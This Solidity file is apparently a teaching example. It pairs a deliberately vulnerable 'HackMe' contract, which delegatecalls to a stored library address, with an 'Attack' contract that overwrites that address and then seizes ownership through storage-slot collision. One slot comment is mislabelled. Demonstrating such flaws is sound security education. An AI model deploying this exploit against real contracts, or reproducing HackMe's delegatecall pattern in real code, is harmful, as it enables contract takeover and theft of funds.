// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;

contract Lib {
    uint public  something; // slot 0

    function doSomething(uint _new) public  {
        something = _new;
    }
}

contract HackMe{
    address public libAddress; // slot 0
    address public  owner; // slot 1


    constructor(address _Lib) {
        libAddress = _Lib;
        owner = msg.sender;
    }

    function doSomething(uint _new) public {
        (bool ok, ) = libAddress.delegatecall(
            abi.encodeWithSignature("doSomething(uint256)", _new)
        );
        require(ok, "delegatecall failed");
    }
}

contract Attack{
    address public Lib; //slot 0
    address public  owner; // slot 1
    HackMe hackme;  // slot 3

    constructor(HackMe _hackMe){
        hackme=HackMe(_hackMe);
    }

    function attackFUN() public {
        hackme.doSomething(uint(uint160(address(this))));
        // after 37 line of code compliation now Lib in Hackme contract is address of Attack Contract 
        //so next time hackme.doSomething will call Attack Contract doSomething Function and change the owner
        hackme.doSomething(1);
    }

    function doSomething(uint ) public {
        owner=msg.sender;
    }
}